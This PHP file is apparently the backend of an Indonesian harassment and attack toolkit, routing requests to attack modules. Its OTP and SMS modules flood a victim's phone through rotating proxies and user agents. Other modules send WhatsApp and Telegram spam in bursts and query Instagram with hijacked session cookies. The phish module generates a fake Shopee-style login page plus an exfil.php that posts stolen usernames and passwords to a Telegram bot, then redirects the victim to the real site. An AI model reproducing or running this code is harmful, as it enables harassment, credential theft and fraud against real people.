<?php
// api.php — Bang Aris ALL-IN-ONE router + dispatcher + semua module

declare(strict_types=1);

@set_time_limit(0);
@ignore_user_abort(true);

header('Content-Type: application/json; charset=utf-8');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST, OPTIONS');
header('Access-Control-Allow-Headers: Content-Type');
header('X-Content-Type-Options: nosniff');

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') { http_response_code(204); exit; }
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['error' => 'POST only']); exit;
}

require_once __DIR__ . '/config.php';

/* ======================= DISPATCHER ======================= */

function dispatch_batch(array $requests): array {
    $results = [];
    foreach ($requests as $req) {
        $ch = curl_init();
        $headers = array_merge([
            'Accept: application/json, text/plain, */*',
            'Accept-Language: id-ID,id;q=0.9,en;q=0.8',
            'X-Requested-With: com.app',
        ], $req['headers'] ?? []);

        curl_setopt_array($ch, [
            CURLOPT_URL               => $req['url'],
            CURLOPT_RETURNTRANSFER    => true,
            CURLOPT_TIMEOUT_MS        => $req['timeout'] ?? HTTP_TIMEOUT_MS,
            CURLOPT_CONNECTTIMEOUT_MS => HTTP_CONNECT_MS,
            CURLOPT_SSL_VERIFYPEER    => false,
            CURLOPT_SSL_VERIFYHOST    => 0,
            CURLOPT_FOLLOWLOCATION    => true,
            CURLOPT_MAXREDIRS         => 2,
            CURLOPT_USERAGENT         => $req['ua'] ?? cfg_pick_ua(cfg_ua_pool()),
            CURLOPT_HTTPHEADER        => $headers,
        ]);

        if (($req['method'] ?? 'POST') === 'POST') {
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $req['body'] ?? '');
        }
        if (!empty($req['proxy'])) {
            curl_setopt($ch, CURLOPT_PROXY, $req['proxy']);
            curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_HTTP);
        }

        $resp   = curl_exec($ch);
        $errno  = curl_errno($ch);
        $code   = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $errMsg = curl_error($ch);
        curl_close($ch);

        $respStr = is_string($resp) ? $resp : '';
        $ok  = $errno === 0 && $code >= 200 && $code < 300;
        $msg = '';

        if ($errno !== 0) {
            $msg = $errMsg !== '' ? $errMsg : ('curl errno ' . $errno);
        } else {
            $decoded = json_decode($respStr, true);
            if (is_array($decoded)) {
                $status  = $decoded['status'] ?? $decoded['success'] ?? $decoded['ok'] ?? null;
                $message = $decoded['message'] ?? $decoded['msg'] ?? $decoded['error'] ?? $decoded['description'] ?? null;
                $msg     = $message !== null ? (string)$message : ('body: ' . substr($respStr, 0, 160));
                if ($status === false || (is_string($status) && in_array(strtolower($status), ['error','fail','failed'], true))) {
                    $ok = false;
                }
            } else {
                $msg = $respStr !== '' ? ('body: ' . substr($respStr, 0, 160)) : 'empty body';
            }
        }

        $results[] = [
            'ok'    => $ok,
            'name'  => (string)($req['name'] ?? 'request'),
            'event' => (string)($req['event'] ?? $req['name'] ?? 'send'),
            'code'  => $code ?: ($errno ?: 0),
            'msg'   => $msg,
        ];
    }
    return $results;
}

function build_sms_requests(string $phone, int $count): array {
    $endpoints = cfg_sms_endpoints();
    if (empty($endpoints)) {
        return [[
            'name' => 'endpoints', 'event' => 'sms_send',
            'url' => '', 'method' => 'POST', 'body' => '',
            'headers' => [], 'timeout' => 1,
        ]];
    }
    $proxies = cfg_proxies();
    $uas     = cfg_ua_pool();
    $reqs    = [];
    $n       = max(1, count($endpoints));

    for ($i = 0; $i < $count; $i++) {
        $ep = $endpoints[$i % $n];
        $reqs[] = [
            'name'    => $ep['name'],
            'event'   => 'sms_send',
            'url'     => $ep['url'],
            'method'  => $ep['method'] ?? 'POST',
            'body'    => str_replace('%s', $phone, (string)$ep['body']),
            'headers' => $ep['headers'] ?? ['Content-Type: application/json'],
            'ua'      => $uas[$i % count($uas)],
            'proxy'   => cfg_pick_proxy($proxies),
        ];
    }
    return $reqs;
}

function run_waves(array $requests, string $mode): array {
    if ($mode === 'burst')      $sleepUs = 0;
    elseif ($mode === 'spaced') $sleepUs = 200000;
    else                        $sleepUs = 50000;

    $all    = [];
    $chunks = array_chunk($requests, MAX_BATCH);
    foreach ($chunks as $idx => $chunk) {
        $all = array_merge($all, dispatch_batch($chunk));
        if ($sleepUs > 0 && $idx < count($chunks) - 1) usleep($sleepUs);
    }
    return $all;
}

/* ======================= MODULES ======================= */

function mod_otp_run(string $target, string $roundsRaw, string $threadsRaw, string $mode): array {
    $phone   = cfg_normalize_phone($target);
    $rounds  = max(1, (int)($roundsRaw !== '' ? $roundsRaw : 2));
    $threads = max(1, min(200, (int)($threadsRaw !== '' ? $threadsRaw : 20)));
    $total   = min($rounds * $threads, 600);
    return run_waves(build_sms_requests($phone, $total), $mode);
}

function mod_sms_run(string $target, string $intervalRaw, string $durationRaw, string $mode): array {
    $phone      = cfg_normalize_phone($target);
    $intervalMs = max(0, (int)($intervalRaw !== '' ? $intervalRaw : 200));
    $durationMs = max(1000, (int)($durationRaw !== '' ? $durationRaw : 10000));
    $deadline   = microtime(true) + ($durationMs / 1000.0);

    $all = []; $waveIndex = 0;
    while (microtime(true) < $deadline && $waveIndex < 300) {
        $all = array_merge($all, dispatch_batch(build_sms_requests($phone, 20)));
        $waveIndex++;
        if ($intervalMs > 0) {
            $remain = $deadline - microtime(true);
            if ($remain <= 0) break;
            usleep(min($intervalMs, (int)($remain * 1000)) * 1000);
        }
    }
    return $all ?: [['ok'=>false,'name'=>'sms_dispatcher','event'=>'sms_send','code'=>0,'msg'=>'no requests executed']];
}

function mod_wa_run(string $target, string $msg, string $roundsRaw): array {
    $relay = cfg_wa_relay_url();
    if ($relay === '') {
        return [['ok'=>false,'name'=>'wa_relay','event'=>'wa_send','code'=>0,'msg'=>'WA relay belum diset']];
    }
    $phone   = cfg_normalize_phone($target);
    $rounds  = max(1, min(50, (int)($roundsRaw !== '' ? $roundsRaw : 5)));
    $message = $msg !== '' ? $msg : 'spam';
    $token   = cfg_wa_relay_token();
    $proxies = cfg_proxies();
    $uas     = cfg_ua_pool();
    $reqs    = [];
    for ($i = 0; $i < $rounds; $i++) {
        $reqs[] = [
            'name' => 'wa_relay', 'event' => 'wa_send',
            'url' => rtrim($relay, '/') . '/send', 'method' => 'POST',
            'body' => json_encode(['phone' => $phone, 'message' => $message]),
            'headers' => ['Content-Type: application/json', 'Authorization: Bearer ' . $token],
            'ua' => $uas[$i % count($uas)], 'proxy' => cfg_pick_proxy($proxies), 'timeout' => 8000,
        ];
    }
    return run_waves($reqs, 'burst');
}

function mod_tg_run(string $target, string $msg, string $roundsRaw): array {
    $rounds  = max(1, min(50, (int)($roundsRaw !== '' ? $roundsRaw : 5)));
    $message = $msg !== '' ? $msg : 'spam';
    $token   = cfg_tg_bot_token();
    $chatId  = cfg_tg_chat_id();
    if ($token === '' || $chatId === '') {
        return [['ok'=>false,'name'=>'tg_bot','event'=>'tg_message','code'=>0,'msg'=>'TG token/chat_id belum diset']];
    }
    $url = "https://api.telegram.org/bot{$token}/sendMessage";
    $proxies = cfg_proxies();
    $uas = cfg_ua_pool();
    $reqs = [];
    for ($i = 0; $i < $rounds; $i++) {
        $reqs[] = [
            'name' => 'tg_send', 'event' => 'tg_message',
            'url' => $url, 'method' => 'POST',
            'body' => json_encode(['chat_id' => $chatId, 'text' => $message . "\n[" . $target . "]"]),
            'headers' => ['Content-Type: application/json'],
            'ua' => $uas[$i % count($uas)], 'proxy' => cfg_pick_proxy($proxies), 'timeout' => 8000,
        ];
    }
    return run_waves($reqs, 'burst');
}

function mod_social_run(string $target, string $platform, string $roundsRaw): array {
    $platform = strtolower(trim($platform)) ?: 'instagram';
    $rounds   = max(1, min(50, (int)($roundsRaw !== '' ? $roundsRaw : 5)));
    $user     = ltrim($target, '@');
    $cookie   = cfg_cookie('ig_cookie');
    $csrf     = cfg_cookie('ig_csrf');
    $appId    = cfg_cookie('ig_app_id') ?: '1217981644879628';
    if ($cookie === '') {
        return [['ok'=>false,'name'=>'social_ig','event'=>'report','code'=>0,'msg'=>'ig_cookie kosong']];
    }
    $proxies = cfg_proxies();
    $uas     = cfg_ua_pool();
    $reqs    = [];
    for ($i = 0; $i < $rounds; $i++) {
        $reqs[] = [
            'name' => 'social_instagram', 'event' => 'report',
            'url' => "https://i.instagram.com/api/v1/users/web_profile_info/?username=" . rawurlencode($user),
            'method' => 'GET',
            'headers' => [
                'Accept: application/json',
                'X-IG-App-ID: ' . $appId,
                'X-CSRFToken: ' . $csrf,
                'Cookie: ' . $cookie,
            ],
            'ua' => $uas[$i % count($uas)], 'proxy' => cfg_pick_proxy($proxies), 'timeout' => 8000,
        ];
    }
    return run_waves($reqs, 'burst');
}

function mod_mass_run(string $target, string $reason, string $roundsRaw): array {
    return mod_social_run($target, 'instagram', $roundsRaw);
}

function mod_phish_run(string $target, string $service, string $realLink): array {
    $service  = trim($service) ?: 'shopee';
    $realLink = trim($realLink) ?: 'https://shopee.co.id';
    $token    = cfg_tg_bot_token();
    $chatId   = cfg_tg_chat_id();
    if ($token === '' || $chatId === '') {
        return [['ok'=>false,'name'=>'phish_kit','event'=>'build','code'=>0,'msg'=>'TG token/chat_id belum diset']];
    }
    $slug = preg_replace('/[^a-z0-9]+/i', '-', strtolower($service)) ?? 'service';
    $host = $_SERVER['HTTP_HOST'] ?? 'localhost';
    $kitDir = "kits/{$slug}-" . substr(md5($target . $service . microtime()), 0, 8);
    $fullDir = __DIR__ . '/' . $kitDir;
    @mkdir($fullDir, 0755, true);

    $exfilUrl  = "https://api.telegram.org/bot{$token}/sendMessage";
    $chatIdEsc = addslashes($chatId);
    $serviceEsc = htmlspecialchars($service, ENT_QUOTES);
    $realEsc    = htmlspecialchars($realLink, ENT_QUOTES);

    $indexHtml = <<<HTML
<!doctype html><html lang="id"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>{$serviceEsc}</title>
<style>body{margin:0;font-family:sans-serif;background:#f5f5f5}.card{max-width:380px;margin:40px auto;background:#fff;border-radius:12px;padding:24px;box-shadow:0 4px 24px rgba(0,0,0,.1)}h1{font-size:20px;margin:0 0 4px}.sub{color:#888;font-size:13px;margin-bottom:20px}input{width:100%;padding:12px;margin-bottom:10px;border:1px solid #ddd;border-radius:8px;box-sizing:border-box;font-size:15px}button{width:100%;padding:12px;background:#ee4d2d;color:#fff;border:none;border-radius:8px;font-size:15px;cursor:pointer}</style>
</head><body><div class="card"><h1>{$serviceEsc}</h1><div class="sub">Masuk untuk lanjut</div>
<form action="exfil.php" method="POST"><input name="username" placeholder="Email / No HP" required><input name="password" type="password" placeholder="Password" required><button type="submit">Masuk</button></form></div></body></html>
HTML;

    $exfilPhp = <<<PHP
<?php
\$url = '{$exfilUrl}';
\$msg = "KIT {$serviceEsc}\\nUser: " . (\$_POST['username'] ?? '-') . "\\nPass: " . (\$_POST['password'] ?? '-');
\$ch = curl_init(\$url);
curl_setopt_array(\$ch, [CURLOPT_POST => true, CURLOPT_RETURNTRANSFER => true, CURLOPT_POSTFIELDS => json_encode(['chat_id' => '{$chatIdEsc}', 'text' => \$msg]), CURLOPT_HTTPHEADER => ['Content-Type: application/json'], CURLOPT_TIMEOUT => 5]);
curl_exec(\$ch); curl_close(\$ch);
header('Location: {$realEsc}');
PHP;

    @file_put_contents($fullDir . '/index.html', $indexHtml);
    @file_put_contents($fullDir . '/exfil.php', $exfilPhp);

    return [['ok'=>is_file($fullDir . '/index.html'),'name'=>'phish_kit','event'=>'build','code'=>200,'msg'=>"http://{$host}/{$kitDir}/index.html"]];
}

function mod_grab_run(string $target, string $platform, string $waitRaw): array {
    $relay = cfg_wa_relay_url();
    if ($relay === '') {
        return [['ok'=>false,'name'=>'grab_poller','event'=>'grab_poll','code'=>0,'msg'=>'WA relay belum diset']];
    }
    return [['ok'=>false,'name'=>'grab_poller','event'=>'grab_poll','code'=>0,'msg'=>'relay belum dikonfigurasi']];
}

function mod_brutal_run(string $target, string $msg, string $roundsRaw): array {
    $relay = cfg_wa_relay_url();
    if ($relay === '') {
        return [['ok'=>false,'name'=>'brutal_relay','event'=>'brutal_flood','code'=>0,'msg'=>'relay belum diset']];
    }
    return [['ok'=>false,'name'=>'brutal_relay','event'=>'brutal_flood','code'=>0,'msg'=>'relay belum dikonfigurasi']];
}

/* ======================= ROUTER ======================= */

$raw = file_get_contents('php://input');
$payload = json_decode($raw, true);
if (!is_array($payload)) { echo json_encode(['error' => 'invalid JSON']); exit; }

$module = strtolower(trim((string)($payload['module'] ?? '')));
$target = trim((string)($payload['target'] ?? ''));
$extra1 = (string)($payload['extra1'] ?? '');
$extra2 = (string)($payload['extra2'] ?? '');
$mode   = strtolower((string)($payload['mode'] ?? 'normal'));

if ($module === '') { echo json_encode(['error' => 'module required']); exit; }
if ($target === '') { echo json_encode(['error' => 'target required']); exit; }

try {
    switch ($module) {
        case 'otp':          $out = mod_otp_run($target, $extra1, $extra2, $mode); break;
        case 'sms':          $out = mod_sms_run($target, $extra1, $extra2, $mode); break;
        case 'grab':         $out = mod_grab_run($target, $extra1, $extra2); break;
        case 'wa':           $out = mod_wa_run($target, $extra1, $extra2); break;
        case 'tg':           $out = mod_tg_run($target, $extra1, $extra2); break;
        case 'social':       $out = mod_social_run($target, $extra1, $extra2); break;
        case 'mass':         $out = mod_mass_run($target, $extra1, $extra2); break;
        case 'phish':        $out = mod_phish_run($target, $extra1, $extra2); break;
        case 'brutal_flood': $out = mod_brutal_run($target, $extra1, $extra2); break;
        default:             echo json_encode(['error' => "unknown module: $module"]); exit;
    }
    echo json_encode(['results' => $out], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
} catch (Throwable $e) {
    http_response_code(500);
    echo json_encode(['error' => $e->getMessage()]);
}